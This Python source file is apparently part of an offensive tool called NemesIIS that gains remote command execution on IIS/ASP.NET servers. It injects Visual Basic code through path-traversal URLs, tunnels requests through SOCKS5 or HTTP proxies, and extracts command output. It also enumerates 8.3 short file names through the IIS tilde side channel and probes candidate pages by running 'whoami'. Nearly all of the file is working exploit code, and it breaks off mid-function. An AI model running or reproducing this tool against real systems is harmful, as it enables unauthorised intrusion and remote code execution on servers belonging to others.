def _socks5_connect(proxy: ProxyConfig, dest_host: str, dest_port: int,
                    timeout: float) -> socket.socket:
    """Establish a SOCKS5 tunnel to dest_host:dest_port through *proxy*."""
    try:
        sock = socket.create_connection((proxy.host, proxy.port),
                                        timeout=timeout)
    except OSError as exc:
        raise TransportError("cannot connect to proxy %s:%d: %s"
                             % (proxy.host, proxy.port, exc)) from exc
    sock.settimeout(timeout)
    sock.sendall(b"\x05\x01\x00")
    resp = sock.recv(2)
    if len(resp) < 2 or resp[0:1] != b"\x05" or resp[1:2] != b"\x00":
        sock.close()
        raise TransportError("SOCKS5 handshake failed (no-auth not accepted)")
    dest_bytes = dest_host.encode("ascii")
    req = (b"\x05\x01\x00\x03" + struct.pack("B", len(dest_bytes))
           + dest_bytes + struct.pack("!H", dest_port))
    sock.sendall(req)
    resp = sock.recv(10)
    if len(resp) < 2 or resp[1:2] != b"\x00":
        sock.close()
        code = resp[1] if len(resp) > 1 else -1
        raise TransportError("SOCKS5 connect failed (reply code %d)" % code)
    return sock


def http_get(target: Target,
             request_target: str,
             extra_headers: Sequence[str] = (),
             timeout: float = 30.0,
             proxy: Optional[ProxyConfig] = None) -> HttpResponse:
    """Send one GET request and return the parsed response."""
    host_header = "[" + target.host + "]" if ":" in target.host else target.host
    if target.port != _default_port(target.scheme):
        host_header += ":%d" % target.port

    request_lines = [
        "GET %s HTTP/1.1" % request_target,
        "Host: %s" % host_header,
        "User-Agent: Mozilla/5.0 (compatible; NemesIIS)",
        "Accept: */*",
        "Connection: close",
    ]
    request_lines.extend(extra_headers)
    request = ("\r\n".join(request_lines) + "\r\n\r\n").encode("latin-1")

    try:
        if proxy and proxy.scheme == "socks5":
            connection = _socks5_connect(proxy, target.host, target.port,
                                         timeout)
        elif proxy and proxy.scheme == "http":
            try:
                connection = socket.create_connection(
                    (proxy.host, proxy.port), timeout=timeout)
            except OSError as exc:
                raise TransportError("cannot connect to proxy %s:%d: %s"
                                     % (proxy.host, proxy.port, exc)) from exc
            if target.scheme == "https":
                connect_req = ("CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\n\r\n"
                               % (target.host, target.port,
                                  target.host, target.port))
                connection.sendall(connect_req.encode("ascii"))
                connect_resp = connection.recv(4096)
                if b"200" not in connect_resp.split(b"\r\n")[0]:
                    connection.close()
                    raise TransportError(
                        "HTTP proxy CONNECT failed: %s"
                        % connect_resp.split(b"\r\n")[0].decode("latin-1"))
        else:
            try:
                connection = socket.create_connection(
                    (target.host, target.port), timeout=timeout)
            except OSError as exc:
                raise TransportError("cannot connect to %s:%d: %s"
                                     % (target.host, target.port, exc)) from exc
    except TransportError:
        raise
    except OSError as exc:
        raise TransportError("connection failed: %s" % exc) from exc

    try:
        if target.scheme == "https":
            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
            connection = context.wrap_socket(connection,
                                             server_hostname=target.host)
        connection.sendall(request)
        connection.settimeout(timeout)
        chunks = []
        while True:
            try:
                chunk = connection.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            chunks.append(chunk)
    finally:
        connection.close()

    return parse_response(b"".join(chunks))


def _dechunk(data: bytes) -> bytes:
    """Decode a chunked transfer-encoded body."""
    body: List[bytes] = []
    position = 0
    while position < len(data):
        end_of_line = data.find(b"\r\n", position)
        if end_of_line < 0:
            break
        try:
            size = int(data[position:end_of_line].strip(), 16)
        except ValueError:
            break
        if size == 0:
            break
        start = end_of_line + 2
        body.append(data[start:start + size])
        position = start + size + 2
    return b"".join(body)


def parse_response(raw: bytes) -> HttpResponse:
    """Parse a raw HTTP/1.x response into :class:`HttpResponse`."""
    head, separator, body = raw.partition(b"\r\n\r\n")
    if not separator:
        raise TransportError("malformed HTTP response (no header terminator)")

    header_lines = head.decode("latin-1").split("\r\n")
    status_match = re.match(r"HTTP/\d\.\d\s+(\d{3})\s*(.*)", header_lines[0])
    if not status_match:
        raise TransportError("malformed status line: %r" % header_lines[0])

    headers = {}
    for line in header_lines[1:]:
        name, _, value = line.partition(":")
        if name.strip():
            headers[name.strip().lower()] = value.strip()

    if headers.get("transfer-encoding", "").lower() == "chunked":
        body = _dechunk(body)
    elif "content-length" in headers:
        try:
            body = body[:int(headers["content-length"])]
        except ValueError:
            pass

    return HttpResponse(int(status_match.group(1)),
                        status_match.group(2).strip(),
                        headers,
                        body)


# --------------------------------------------------------------------------- #
# Response interpretation
# --------------------------------------------------------------------------- #

class ErrorKind(enum.Enum):
    """Classification of an ASP.NET error page."""

    NONE = "none"
    COMPILE = "compile"
    RUNTIME = "runtime"


@dataclasses.dataclass(frozen=True)
class Diagnosis:
    """What the server told us about a failed injection."""

    kind: ErrorKind
    code: str = ""
    message: str = ""
    hint: str = ""

    def describe(self) -> str:
        if self.kind is ErrorKind.NONE:
            return "no error page"
        parts = [self.kind.value]
        if self.code:
            parts.append(self.code)
        if self.message:
            parts.append(self.message)
        text = ": ".join(parts)
        return text + (" (" + self.hint + ")" if self.hint else "")


_COMPILER_CODE_RE = re.compile(r"\b(BC\d{5}|CS\d{4})\b")
_EXCEPTION_RE = re.compile(r"\bSystem\.[A-Za-z0-9_.]*Exception\b")


def _strip_html(text: str) -> str:
    text = re.sub(r"(?is)<(script|style)\b.*?</\1>", " ", text)
    text = re.sub(r"(?s)<[^>]+>", " ", text)
    return re.sub(r"\s+", " ", html.unescape(text)).strip()


def diagnose(body: bytes, encoding: str = "auto") -> Diagnosis:
    """Extract the compiler error code or exception type from an error page."""
    text = decode_body(body, encoding)
    if not text:
        return Diagnosis(ErrorKind.NONE)
    text = _strip_html(text)

    compiler_match = _COMPILER_CODE_RE.search(text)
    if compiler_match:
        code = compiler_match.group(1)
        tail = text[compiler_match.end():compiler_match.end() + 200].lstrip(" :")
        message = re.split(r"(?<=\.)\s", tail, maxsplit=1)[0][:100].strip()
        hint = COMPILER_HINTS.get(code, "")
        if not hint and code.startswith("CS"):
            hint = "page is compiled as C#; this exploit injects VB code"
        return Diagnosis(ErrorKind.COMPILE, code, message, hint)

    exception_match = _EXCEPTION_RE.search(text)
    if exception_match:
        return Diagnosis(ErrorKind.RUNTIME, "", exception_match.group(0), "")

    return Diagnosis(ErrorKind.NONE)


def decode_body(body: bytes, encoding: str = "auto") -> str:
    """Decode a response body.

    With ``auto`` the body is tried as UTF-8 (ASP.NET error pages) and then as
    latin-1, which never fails.  Command output produced by cmd.exe uses the
    console code page, so pass e.g. ``cp852`` to render it correctly.
    """
    if encoding and encoding != "auto":
        return body.decode(encoding, "replace")
    try:
        return body.decode("utf-8")
    except UnicodeDecodeError:
        return body.decode("latin-1")


# --------------------------------------------------------------------------- #
# Exploitation
# --------------------------------------------------------------------------- #

@dataclasses.dataclass(frozen=True)
class AttemptResult:
    """The outcome of a single injection attempt."""

    page: str
    channel: CommandChannel
    request_target: str
    status_code: int
    body: bytes
    diagnosis: Diagnosis

    @property
    def succeeded(self) -> bool:
        """True when the command output was returned to us."""
        return 200 <= self.status_code < 300

    @property
    def payload_executed(self) -> bool:
        """True when the payload compiled and ran.

        A runtime error proves that the injected type initialiser executed:
        ASP.NET compiles the page, instantiates it (running our
        ``Shared Sub New``) and only then calls into page code.  The output is
        lost because the buffered response is replaced by the error page.
        """
        return self.succeeded or self.diagnosis.kind is ErrorKind.RUNTIME


def run_attempt(target: Target,
                page: str,
                command: str,
                channel: CommandChannel,
                max_url_length: int,
                timeout: float,
                rng: random.Random,
                encoding: str = "auto",
                max_query_length: int = DEFAULT_MAX_QUERY_LENGTH,
                gadget: TraversalGadget = TraversalGadget.TRIPLE_DOT,
                proxy: Optional[ProxyConfig] = None,
                flush: bool = False,
                custom_vb: Optional[str] = None,
                method_body: bool = False,
                compact: bool = False,
                ) -> AttemptResult:
    """Perform one injection attempt and return the result."""
    payload = build_payload(command, channel, flush=flush, custom_vb=custom_vb,
                            method_body=method_body, compact=compact)
    injection = build_injection_path(payload, page, max_url_length, rng,
                                     gadget=gadget)

    request_target = injection.request_target
    extra_headers: List[str] = []
    if custom_vb is None and channel is CommandChannel.QUERY:
        request_target += build_query(command, max_query_length)
    elif custom_vb is None and channel is CommandChannel.HEADER:
        if not command.isascii():
            raise ChannelError("the header channel only supports ASCII commands")
        extra_headers.append("%s: %s" % (HEADER_NAME, command))

    response = http_get(target, request_target, extra_headers, timeout,
                        proxy=proxy)
    diagnosis = (Diagnosis(ErrorKind.NONE) if response.succeeded
                 else diagnose(response.body, encoding))
    return AttemptResult(page, channel, request_target, response.status_code,
                         response.body, diagnosis)


def run_winsxs_attempt(target: Target,
                       winsxs_dir: str,
                       command: str,
                       channel: CommandChannel,
                       depth: int,
                       timeout: float,
                       rng: random.Random,
                       encoding: str = "auto",
                       max_query_length: int = DEFAULT_MAX_QUERY_LENGTH,
                       gadget: TraversalGadget = TraversalGadget.TRIPLE_DOT,
                       proxy: Optional[ProxyConfig] = None,
                       page: str = WINSXS_PAGE,
                       ) -> AttemptResult:
    """Perform one WinSxS injection attempt."""
    payload = build_payload(command, channel)
    injection = build_winsxs_path(payload, winsxs_dir, depth, rng, gadget,
                                  page=page)

    request_target = injection.request_target
    extra_headers: List[str] = []
    if channel is CommandChannel.QUERY:
        request_target += build_query(command, max_query_length)
    elif channel is CommandChannel.HEADER:
        if not command.isascii():
            raise ChannelError("the header channel only supports ASCII commands")
        extra_headers.append("%s: %s" % (HEADER_NAME, command))

    response = http_get(target, request_target, extra_headers, timeout,
                        proxy=proxy)
    diagnosis = (Diagnosis(ErrorKind.NONE) if response.succeeded
                 else diagnose(response.body, encoding))
    page = "WinSxS/" + winsxs_dir[:40] + "..."
    return AttemptResult(page, channel, request_target, response.status_code,
                         response.body, diagnosis)


def _log_attempt(result: AttemptResult, verbose: bool) -> None:
    LOG.info("%s via %s -> HTTP %d", result.page, result.channel.value,
             result.status_code)
    if verbose:
        LOG.debug("request target: %s", result.request_target)
    if not result.succeeded:
        LOG.warning("%s: %s", result.page, result.diagnosis.describe())


def _emit_output(result: AttemptResult, encoding: str) -> None:
    """Write the command output contained in *result* to stdout."""
    output = decode_body(result.body, encoding)
    sys.stdout.write(output)
    if not output.endswith("\n"):
        sys.stdout.write("\n")


def exploit(target: Target,
            pages: Sequence[str],
            command: str,
            requested_channel: Optional[CommandChannel],
            max_url_length: int,
            attempts: int,
            timeout: float,
            rng: random.Random,
            encoding: str,
            verbose: bool,
            max_query_length: int = DEFAULT_MAX_QUERY_LENGTH,
            gadgets: Sequence[TraversalGadget] = (TraversalGadget.TRIPLE_DOT,),
            mode: ExploitMode = ExploitMode.VBPAGE,
            winsxs_dirs: Sequence[str] = (),
            depth: int = DEFAULT_WEBROOT_DEPTH,
            proxy: Optional[ProxyConfig] = None,
            use_flush: bool = False,
            custom_vb: Optional[str] = None,
            compact: bool = False,
            ) -> int:
    """Try every page/channel/gadget combination and print the command output.

    Pages are tried in order of preference: the first page that returns the
    command output wins.  Pages whose payload compiled but whose page code
    threw are remembered as a fallback, because they prove code execution even
    though the output was discarded.
    """
    channels = select_channels(command, requested_channel)
    LOG.info("mode: %s, command: %r, gadgets: %s, channels: %s",
             mode.value, command,
             "+".join(g.value for g in gadgets),
             ", ".join(ch.value for ch in channels))

    last_diagnosis = Diagnosis(ErrorKind.NONE)
    last_status = 0
    requests_sent = 0
    transport_failures = 0
    last_transport_error = ""
    executed_without_output: List[AttemptResult] = []

    def _handle_result(result: AttemptResult,
                       is_flush: bool = False) -> Optional[int]:
        """Process an attempt result. Returns exit code or None to continue."""
        nonlocal last_status, last_diagnosis, requests_sent
        requests_sent += 1
        last_status = result.status_code
        _log_attempt(result, verbose)
        if result.succeeded:
            if is_flush:
                extracted = extract_flushed_output(result.body, encoding)
                if extracted is not None:
                    sys.stdout.write(extracted)
                    if not extracted.endswith("\n"):
                        sys.stdout.write("\n")
                    return 0
            _emit_output(result, encoding)
            return 0
        if is_flush and not result.succeeded:
            extracted = extract_flushed_output(result.body, encoding)
            if extracted is not None:
                LOG.info("%s: extracted output from flushed response "
                         "(HTTP %d)", result.page, result.status_code)
                sys.stdout.write(extracted)
                if not extracted.endswith("\n"):
                    sys.stdout.write("\n")
                return 0
        if result.diagnosis.kind is ErrorKind.RUNTIME:
            LOG.warning("%s: payload executed, then the page raised %s "
                        "(ASP.NET discarded the buffered output)",
                        result.page, result.diagnosis.code or "an exception")
            executed_without_output.append(result)
            return None
        last_diagnosis = result.diagnosis
        return None

    # -- WinSxS mode --
    if mode in (ExploitMode.WINSXS, ExploitMode.AUTO):
        vehicles: List[Tuple[str, str]] = []
        if winsxs_dirs:
            vehicles = [(d, WINSXS_PAGE) for d in winsxs_dirs]
        else:
            vehicles = [(d, WINSXS_PAGE) for d in KNOWN_WINSXS_DIRS]
            vehicles += list(KNOWN_PSWA_DIRS)
        LOG.info("trying WinSxS mode: %d directories, depth=%d",
                 len(vehicles), depth)
        consecutive_400 = 0
        consecutive_403 = 0
        for wdir, wpage in vehicles:
            early_stop = False
            for gadget in gadgets:
                if early_stop:
                    break
                for channel in channels:
                    for attempt in range(1, attempts + 1):
                        try:
                            result = run_winsxs_attempt(
                                target, wdir, command, channel, depth,
                                timeout, rng, encoding, max_query_length,
                                gadget, proxy=proxy, page=wpage)
                        except (PayloadTooLargeError, ChannelError) as exc:
                            LOG.debug("WinSxS/%s/%s: %s", gadget.value,
                                      channel.value, exc)
                            break
                        except TransportError as exc:
                            LOG.warning("WinSxS: %s", exc)
                            transport_failures += 1
                            last_transport_error = str(exc)
                            continue
                        exit_code = _handle_result(result)
                        if exit_code is not None:
                            return exit_code
                        if result.diagnosis.kind is ErrorKind.COMPILE:
                            break
                        if result.status_code == 404:
                            break
                        if result.status_code == 400:
                            consecutive_400 += 1
                            if consecutive_400 >= 2:
                                LOG.info("two consecutive 400s - target may "
                                         "be patched, stopping WinSxS scan")
                                early_stop = True
                            break
                        elif result.status_code == 403:
                            consecutive_403 += 1
                            if consecutive_403 >= 3:
                                LOG.info("three consecutive 403s - URL shape "
                                         "is blocked, stopping WinSxS scan")
                                early_stop = True
                            break
                        else:
                            consecutive_400 = 0
                            consecutive_403 = 0
            if early_stop:
                break
        if mode is ExploitMode.WINSXS:
            pass
        else:
            LOG.info("WinSxS mode did not succeed, trying vbpage mode")

    # -- VB page mode --
    if mode in (ExploitMode.VBPAGE, ExploitMode.AUTO):
        for page in pages:
            page_rejected = False
            for gadget in gadgets:
                if page_rejected:
                    break
                for channel in channels:
                    for attempt in range(1, attempts + 1):
                        try:
                            result = run_attempt(
                                target, page, command, channel,
                                max_url_length, timeout, rng, encoding,
                                max_query_length, gadget, proxy=proxy,
                                flush=use_flush,
                                custom_vb=custom_vb,
                                compact=compact)
                        except PageTooLongError as exc:
                            LOG.warning("%s: %s", page, exc)
                            page_rejected = True
                            break
                        except PayloadTooLargeError as exc:
                            LOG.debug("%s/%s: standard payload too large, "
                                      "trying method-body (shorter)",
                                      page, channel.value)
                            try:
                                mb_result = run_attempt(
                                    target, page, command, channel,
                                    max_url_length, timeout, rng,
                                    encoding, max_query_length, gadget,
                                    proxy=proxy, flush=use_flush,
                                    custom_vb=custom_vb,
                                    method_body=True)
                            except (PayloadTooLargeError, PageTooLongError,
                                    ChannelError, TransportError) as exc2:
                                LOG.debug("%s/%s: method-body fallback "
                                          "also failed: %s",
                                          page, channel.value, exc2)
                                break
                            exit_code = _handle_result(
                                mb_result, is_flush=use_flush)
                            if exit_code is not None:
                                return exit_code
                            if mb_result.diagnosis.kind is ErrorKind.RUNTIME:
                                if not use_flush:
                                    LOG.info("%s: method-body + flush "
                                             "(payload overflow fallback)",
                                             page)
                                    try:
                                        mbf = run_attempt(
                                            target, page, command,
                                            channel, max_url_length,
                                            timeout, rng, encoding,
                                            max_query_length, gadget,
                                            proxy=proxy, flush=True,
                                            custom_vb=custom_vb,
                                            method_body=True)
                                    except (PayloadTooLargeError,
                                            PageTooLongError,
                                            TransportError):
                                        pass
                                    else:
                                        exit_code = _handle_result(
                                            mbf, is_flush=True)
                                        if exit_code is not None:
                                            return exit_code
                            break
                        except ChannelError as exc:
                            LOG.warning("%s/%s: %s", page, channel.value, exc)
                            page_rejected = True
                            break
                        except TransportError as exc:
                            LOG.warning("%s/%s: %s", page, channel.value, exc)
                            transport_failures += 1
                            last_transport_error = str(exc)
                            continue
                        exit_code = _handle_result(
                            result, is_flush=use_flush)
                        if exit_code is not None:
                            return exit_code
                        if result.diagnosis.kind is ErrorKind.RUNTIME:
                            if not use_flush:
                                LOG.info("%s: retrying with flush payload "
                                         "to extract output", page)
                                try:
                                    flush_result = run_attempt(
                                        target, page, command, channel,
                                        max_url_length, timeout, rng,
                                        encoding, max_query_length, gadget,
                                        proxy=proxy, flush=True,
                                        custom_vb=custom_vb,
                                        compact=compact)
                                except (PageTooLongError,
                                        PayloadTooLargeError) as exc:
                                    LOG.warning("%s: flush payload does "
                                                "not fit: %s", page, exc)
                                except TransportError as exc:
                                    LOG.warning("%s: flush retry: %s",
                                                page, exc)
                                else:
                                    exit_code = _handle_result(
                                        flush_result, is_flush=True)
                                    if exit_code is not None:
                                        return exit_code
                            page_rejected = True
                            break
                        if result.diagnosis.kind is ErrorKind.COMPILE:
                            if result.diagnosis.code == "BC30289":
                                LOG.info("%s: page has no code block, "
                                         "retrying with method-body payload",
                                         page)
                                try:
                                    mb_result = run_attempt(
                                        target, page, command, channel,
                                        max_url_length, timeout, rng,
                                        encoding, max_query_length, gadget,
                                        proxy=proxy, flush=use_flush,
                                        custom_vb=custom_vb,
                                        method_body=True)
                                except (PageTooLongError,
                                        PayloadTooLargeError) as exc:
                                    LOG.warning("%s: method-body payload "
                                                "does not fit: %s", page, exc)
                                except TransportError as exc:
                                    LOG.warning("%s: method-body retry: %s",
                                                page, exc)
                                else:
                                    exit_code = _handle_result(
                                        mb_result, is_flush=use_flush)
                                    if exit_code is not None:
                                        return exit_code
                                    if mb_result.diagnosis.kind is ErrorKind.RUNTIME:
                                        if not use_flush:
                                            LOG.info("%s: method-body + flush",
                                                     page)
                                            try:
                                                mbf = run_attempt(
                                                    target, page, command,
                                                    channel, max_url_length,
                                                    timeout, rng, encoding,
                                                    max_query_length, gadget,
                                                    proxy=proxy, flush=True,
                                                    custom_vb=custom_vb,
                                                    method_body=True)
                                            except (PageTooLongError,
                                                    PayloadTooLargeError,
                                                    TransportError):
                                                pass
                                            else:
                                                exit_code = _handle_result(
                                                    mbf, is_flush=True)
                                                if exit_code is not None:
                                                    return exit_code
                            page_rejected = True
                            break
                        if result.status_code == 404:
                            page_rejected = True
                            break
                        if attempt < attempts:
                            LOG.info("retrying %s (%d/%d)", page,
                                     attempt + 1, attempts)
                    if page_rejected:
                        break

    if executed_without_output:
        if not use_flush:
            LOG.warning("code execution confirmed on %s but output was "
                        "discarded; re-run with --flush to extract it",
                        ", ".join(r.page for r in executed_without_output))
        else:
            LOG.warning("code execution confirmed on %s but flush "
                        "extraction also failed",
                        ", ".join(r.page for r in executed_without_output))
        return 3

    if requests_sent == 0:
        if transport_failures:
            LOG.error("could not reach %s:%d after %d attempt(s): %s",
                      target.host, target.port, transport_failures,
                      last_transport_error)
        else:
            LOG.error("no request could be built: every candidate was "
                      "rejected locally (see warnings above)")
        return 1

    LOG.error("no target accepted the payload: HTTP %d, %s", last_status,
              last_diagnosis.describe())
    if mode in (ExploitMode.VBPAGE, ExploitMode.AUTO):
        LOG.error("check that a VB page exists in the site root, that "
                  "maxUrlLength >= %d and that System.Web is not patched",
                  MIN_PADDING + 1 + 22)
    if mode in (ExploitMode.WINSXS, ExploitMode.AUTO):
        LOG.error("WinSxS mode requires the traversal to reach "
                  "C:\\Windows\\WinSxS; try adjusting --depth or providing "
                  "the exact --winsxs-dir for the target's .NET version")
    return 1


# --------------------------------------------------------------------------- #
# IIS 8.3 short-name enumeration
# --------------------------------------------------------------------------- #

# The IIS tilde enumeration side-channel exploits how IIS + Windows handle
# requests containing the 8.3 short-name wildcard character '~'.  A request
# to '/<prefix>~<n>.<ext>*/' returns a different HTTP status (typically 404.0
# vs 404.11 or even 200/400) depending on whether a matching short name exists
# in the directory.  By iterating through characters we can enumerate short
# file names on the target, then map them back to discover full page names.
#
# Signal detection:
#   EXISTS   = status where /x*~1*/.aspx for a known-good prefix returns
#   NOTEXIST = status where /9*~1*/.aspx (very unlikely prefix) returns
# Then for each letter/digit prefix, compare the status to decide.

SHORTNAME_CHARS = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_-"
SHORTNAME_MAX_PREFIX = 6
SHORTNAME_EXTENSIONS = ("ASP", "ASH", "ASM", "MAS")


def enumerate_shortnames(target: Target,
                         timeout: float,
                         proxy: Optional[ProxyConfig] = None,
                         ) -> List[str]:
    """Enumerate 8.3 short names of ASP.NET files on the target's webroot.

    Uses the IIS tilde enumeration side-channel: requests to ``/*~1*``
    return a distinguishable response (often 404 substatus 11, or 400)
    when a matching short name exists.  Returns a list of discovered
    short-name prefixes with their extensions (e.g. ``['DEFAUL~1.ASP']``).

    This is a *discovery* step — the returned names hint at what full-length
    ``.aspx`` file names exist, which the caller can then try.
    """
    def _probe_path(path: str) -> int:
        """Return the HTTP status code for a tilde probe request."""
        try:
            resp = http_get(target, path, [], timeout, proxy=proxy)
            return resp.status_code
        except (OSError, TransportError):
            return -1

    # Calibrate: determine what "exists" looks like vs "not exists".
    # A known-impossible prefix (e.g. '999999') gives the baseline for
    # "not found".  We test with a wildcard pattern that cannot match.
    baseline = _probe_path("/999999~1*/.aspx")
    if baseline == -1:
        LOG.error("cannot reach target for short-name enumeration")
        return []
    LOG.info("tilde enum baseline: HTTP %d for non-existent short name",
             baseline)

    # Phase 1: discover which single-char prefixes have a match.
    found_prefixes: List[str] = []
    for char in SHORTNAME_CHARS:
        status = _probe_path("/%s*~1*/.aspx" % char)
        if status != baseline and status != -1:
            found_prefixes.append(char)

    if not found_prefixes:
        LOG.info("no short-name prefixes discovered")
        return []

    LOG.info("short-name prefixes with matches: %s", " ".join(found_prefixes))

    # Phase 2: extend each prefix character by character up to 6 chars.
    discovered: List[str] = []
    queue = list(found_prefixes)
    while queue:
        prefix = queue.pop(0)
        if len(prefix) >= SHORTNAME_MAX_PREFIX:
            discovered.append(prefix)
            continue
        extended_any = False
        for char in SHORTNAME_CHARS:
            candidate = prefix + char
            status = _probe_path("/%s*~1*/.aspx" % candidate)
            if status != baseline and status != -1:
                queue.append(candidate)
                extended_any = True
        if not extended_any:
            discovered.append(prefix)

    LOG.info("discovered %d short-name prefix(es)", len(discovered))

    # Phase 3: determine extensions (ASP, ASH, ASM, MAS).
    results: List[str] = []
    for prefix in discovered:
        for ext in SHORTNAME_EXTENSIONS:
            # Try each extension character
            ext_match = True
            test_ext = ""
            for i, ec in enumerate(ext):
                status = _probe_path("/%s~1.%s*/.aspx" % (prefix, test_ext + ec))
                if status == baseline or status == -1:
                    ext_match = False
                    break
                test_ext += ec
            if ext_match:
                shortname = "%s~1.%s" % (prefix, ext)
                results.append(shortname)
                LOG.info("found: %s", shortname)

    return results


def shortnames_to_page_hints(shortnames: Sequence[str]) -> List[str]:
    """Convert 8.3 short names to plausible full page names for exploitation.

    The 8.3 name ``DEFAUL~1.ASP`` hints at ``Default.aspx``.
    ``WEBFOR~1.ASP`` hints at ``WebForm1.aspx``.  We return a heuristic
    list sorted by likelihood.
    """
    # Mapping of known short name prefixes to their full names
    KNOWN_MAPPINGS: Dict[str, List[str]] = {
        "DEFAUL": ["Default.aspx", "default.aspx"],
        "WEBFOR": ["WebForm1.aspx", "WebForm2.aspx"],
        "LOGIN~": ["Login.aspx", "login.aspx"],
        "LOGOU~": ["Logout.aspx"],
        "INDEX~": ["Index.aspx", "index.aspx"],
        "ADMIN~": ["Admin.aspx", "admin.aspx"],
        "ERROR~": ["Error.aspx", "error.aspx"],
        "CONTAC": ["Contact.aspx"],
        "SEARCH": ["Search.aspx"],
        "REGIST": ["Register.aspx"],
        "ACCOUN": ["Account.aspx"],
        "PROFIL": ["Profile.aspx"],
        "SETTIN": ["Settings.aspx"],
        "UPLOAD": ["Upload.aspx"],
        "REPORT": ["Report.aspx"],
        "DASHBO": ["Dashboard.aspx"],
        "STATUS": ["Status.aspx"],
        "HEALTH": ["Health.aspx"],
        "HANDLE": ["Handler.ashx"],
        "SERVIC": ["Service.aspx", "Service.asmx", "Service.ashx"],
        "DOWNLO": ["Download.ashx"],
        "EXPORT": ["Export.ashx"],
        "IMPORT": ["Import.ashx"],
    }
    EXT_MAP = {"ASP": ".aspx", "ASH": ".ashx", "ASM": ".asmx", "MAS": ".master"}

    hints: List[str] = []
    seen: set = set()
    for sn in shortnames:
        parts = sn.split("~")
        if not parts:
            continue
        prefix = parts[0].upper()
        # Check known mappings
        for known_prefix, names in KNOWN_MAPPINGS.items():
            if prefix.startswith(known_prefix[:len(prefix)]):
                for name in names:
                    if name not in seen:
                        hints.append(name)
                        seen.add(name)
        # Also generate guesses from the extension
        ext_part = sn.split(".")[-1].upper() if "." in sn else ""
        full_ext = EXT_MAP.get(ext_part, ".aspx")
        # Short pages (1-5 chars) might be exact: x.aspx, p.aspx etc.
        if len(prefix) <= 5:
            for name in [prefix.lower() + full_ext, prefix + full_ext]:
                if name not in seen:
                    hints.append(name)
                    seen.add(name)
    return hints


def probe(target: Target,
          pages: Sequence[str],
          max_url_length: int,
          timeout: float,
          rng: random.Random,
          encoding: str,
          verbose: bool,
          gadgets: Sequence[TraversalGadget] = (TraversalGadget.TRIPLE_DOT,),
          mode: ExploitMode = ExploitMode.VBPAGE,
          winsxs_dirs: Sequence[str] = (),
          depth: int = DEFAULT_WEBROOT_DEPTH,
          proxy: Optional[ProxyConfig] = None,
          ) -> int:
    """Report which candidate pages/WinSxS dirs can host the payload.

    A page is reported as injectable when the command output comes back, and
    as executable when the payload ran but the page's own code then threw.
    """
    injectable: List[str] = []
    executable: List[str] = []
    rows: List[Tuple[str, str, str]] = []

    # Probe WinSxS directories
    if mode in (ExploitMode.WINSXS, ExploitMode.AUTO):
        vehicles: List[Tuple[str, str]] = []
        if winsxs_dirs:
            vehicles = [(d, WINSXS_PAGE) for d in winsxs_dirs]
        else:
            vehicles = [(d, WINSXS_PAGE) for d in KNOWN_WINSXS_DIRS]
            vehicles += list(KNOWN_PSWA_DIRS)
        LOG.info("probing %d WinSxS dir(s) with %d gadget(s) on %s",
                 len(vehicles), len(gadgets), target.host)
        consecutive_400 = 0
        consecutive_403 = 0
        early_stop = False
        for wdir, wpage in vehicles:
            if early_stop:
                break
            short = "WinSxS/" + wdir[:45] + "..."
            best_result = None
            for gadget in gadgets:
                if early_stop:
                    break
                try:
                    result = run_winsxs_attempt(
                        target, wdir, "whoami", CommandChannel.INLINE,
                        depth, timeout, rng, encoding, gadget=gadget,
                        proxy=proxy, page=wpage)
                except (PayloadTooLargeError, ChannelError, TransportError) as exc:
                    if best_result is None:
                        rows.append((short + " [" + gadget.value + "]",
                                     "-", str(exc)))
                    continue
                label = short + " [" + gadget.value + "]"
                if result.succeeded:
                    injectable.append(label)
                    rows.append((label, "200", "injectable"))
                    break
                elif result.payload_executed:
                    executable.append(label)
                    rows.append((label, str(result.status_code),
                                 "executed, output discarded"))
                    break
                else:
                    rows.append((label, str(result.status_code),
                                 result.diagnosis.describe()))
                if result.status_code == 400:
                    consecutive_400 += 1
                    if consecutive_400 >= 2:
                        LOG.info("two consecutive 400s during probe - "
                                 "target may be patched")
                        early_stop = True
                    break
                elif result.status_code == 403:
                    consecutive_403 += 1
                    if consecutive_403 >= 3:
                        LOG.info("three consecutive 403s during probe - "
                                 "URL shape is blocked")
                        early_stop = True
                    break
                else:
                    consecutive_400 = 0
                    consecutive_403 = 0
                best_result = result

    # Probe VB pages
    if mode in (ExploitMode.VBPAGE, ExploitMode.AUTO):
        LOG.info("probing %d candidate page(s) with %d gadget(s) on %s",
                 len(pages), len(gadgets), target.host)
        for page in pages:
            best_result = None
            for gadget in gadgets:
                try:
                    result = run_attempt(target, page, "whoami",
                                         CommandChannel.INLINE,
                                         max_url_length, timeout, rng,
                                         encoding, gadget=gadget,
                                         proxy=proxy)
                except (PageTooLongError, PayloadTooLargeError,
                        TransportError) as exc:
                    if best_result is None:
                        rows.append((page + " [" + gadget.value + "]",
                                     "-", str(exc)))
                    continue
                label = page + " [" + gadget.value + "]"
                if result.succeeded:
                    injectable.append(label)
                    rows.append((label, "200", "injectable"))
                    break
                elif result.payload_executed:
                    executable.append(label)
                    rows.append((label, str(result.status_code),
                                 "executed, output discarded"))
                    break
                elif (result.diagnosis.kind is ErrorKind.COMPILE
                      and result.diagnosis.code == "BC30289"):
                    try:
                        mb_result = run_attempt(
                            target, page, "whoami",
                            CommandChannel.INLINE,
                            max_url_length, timeout, rng,
                            encoding, gadget=gadget, proxy=proxy,
                            method_body=True)
                    except (PageTooLongError, PayloadTooLargeError,
                            TransportError):
                        rows.append((label, str(result.status_code),
                                     result.diagnosis.describe()))
                    else:
                        if mb_result.succeeded:
                            injectable.append(label)
                            rows.append((label, "200",
                                         "injectable (method-body)"))
                            break
                        elif mb_result.payload_executed:
                            executable.append(label)
                            rows.append((label,
                                         str(mb_result.status_code),
                                         "executed (method-body), "
                                         "output discarded"))
                            break
                        else:
                            rows.append((label,
                                         str(mb_result.status_code),
                                         mb_result.diagnosis.describe()))
                else:
                    rows.append((label, str(result.status_code),
                                 result.diagnosis.describe()))
                best_result = result

    if not rows:
        LOG.error("nothing to probe")
        return 1

    width = max([len(row[0]) for row in rows] + [len("TARGET")])
    sys.stdout.write("%-*s  %-6s  %s\n" % (width, "TARGET", "STATUS", "DETAIL"))
    for target_name, status, detail in rows:
        sys.stdout.write("%-*s  %-6s  %s\n" % (width, target_name, status,
                                                detail))

    if injectable:
